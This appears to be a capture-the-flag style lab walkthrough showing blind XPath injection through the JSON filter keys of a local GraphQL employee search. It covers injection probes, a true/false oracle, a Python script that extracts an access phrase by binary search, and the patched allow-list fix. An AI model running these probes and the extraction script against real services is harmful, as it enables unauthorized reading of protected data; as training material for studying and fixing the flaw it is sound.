# GQL-08 · Employee filter: JSON variable keys that become predicates

**Goal:** open the Board meeting pack BB-04 with its per-reset access phrase.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** GraphQL, `http://127.0.0.1:8780/graphql`.

1. Get an API token, and read the schema (introspection is on): `employees(filter: JSON): [Employee!]!` takes "an
   object of directory fields and the values they must equal"; `openBriefing(id: ID!, accessPhrase: String!)` opens a
   Board meeting pack.

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Search with a filter variable. Save as `find.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($f: JSON) { employees(filter: $f) { id displayName title location } }",
    "variables": {"f": {"title": "Operations Analyst", "department": "Operations"}}}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @find.json http://127.0.0.1:8780/graphql
   ```

   The Operations Analysts come back, Jordan Reyes among them.
3. Test the values, then the keys:
   * `{"title": "O'Brien"}` returns `[]` without an error: values are quoted correctly.
   * `{"nickname": "x"}` returns `[]` without an error: the field name is not checked.
   * `{"title)": "x"}` fails with `extensions.code` `QUERY_ERROR` ("The filter could not be applied."): the key is
     part of the query, `/directory/employee[@listed='true' and {key}='{value}']`.
4. A key can hold a whole condition. With the key `('a'='a') and title` and the value `Operations Analyst` the
   predicate is `@listed='true' and ('a'='a') and title='Operations Analyst'`: people come back. With `('a'='b')`
   the list is empty. That is the oracle:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($f: JSON) { employees(filter: $f) { id } }",
    "variables": {"f": {"('a'='a') and title": "Operations Analyst"}}}
   ```

5. Map the document, one yes/no question at a time:
   * `count(/directory/*[not(self::employee)]) = 1`: one section besides the employees, the last child;
   * `string-length(name(/directory/*[last()])) = 15`, then its letters with `substring(name(/directory/*[last()]),n,1)='b'`
     and so on: `board-briefings`;
   * `count(/directory/board-briefings/briefing) = 5`, `count(/directory/board-briefings/briefing[1]/@*) = 4`, and
     the attribute names with `name(/directory/board-briefings/briefing[1]/@*[4]) = 'access-phrase'`;
   * `starts-with(/directory/board-briefings/briefing[@id='BB-04']/@access-phrase, 'BRF-')` and
     `string-length(…) = 14`. The other packs' phrases show the format: `BRF-` and 10 characters of
     `ABCDEFGHJKLMNPQRSTUVWXYZ23456789`.
6. Read the 10 characters with the index trick (about 5 requests a character):

   ```python
   import json, urllib.request
   TOKEN = "…"
   ALPHABET = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
   PHRASE = "/directory/board-briefings/briefing[@id='BB-04']/@access-phrase"
   def oracle(cond):
       body = {"query": "query ($f: JSON) { employees(filter: $f) { id } }",
               "variables": {"f": {f"({cond}) and title": "Operations Analyst"}}}
       req = urllib.request.Request("http://127.0.0.1:8780/graphql", json.dumps(body).encode(), headers={
           "Authorization": "Bearer " + TOKEN, "Content-Type": "application/json"})
       return bool(json.load(urllib.request.urlopen(req))["data"]["employees"])
   phrase = "BRF-"
   for n in range(5, 15):
       lo, hi = 0, len(ALPHABET)
       while hi - lo > 1:
           mid = (lo + hi) // 2
           if oracle(f"string-length(substring-before('{ALPHABET}', substring({PHRASE},{n},1))) < {mid}"):
               hi = mid
           else:
               lo = mid
       phrase += ALPHABET[lo]
   print(phrase)
   ```

7. Open the pack. Save as `open.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "mutation ($id: ID!, $phrase: String!) { openBriefing(id: $id, accessPhrase: $phrase) { id title meetingDate sponsor } }",
    "variables": {"id": "BB-04", "phrase": "BRF-XXXXXXXXXX"}}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @open.json http://127.0.0.1:8780/graphql
   ```

   The response is "Acquisition of Corvel Analytics: final approval". The lab is solved.
8. The patched build accepts only the keys `title`, `department` and `location`, which choose bound variables of a
   fixed expression: the injected key is refused with "Filter on title, department or location."
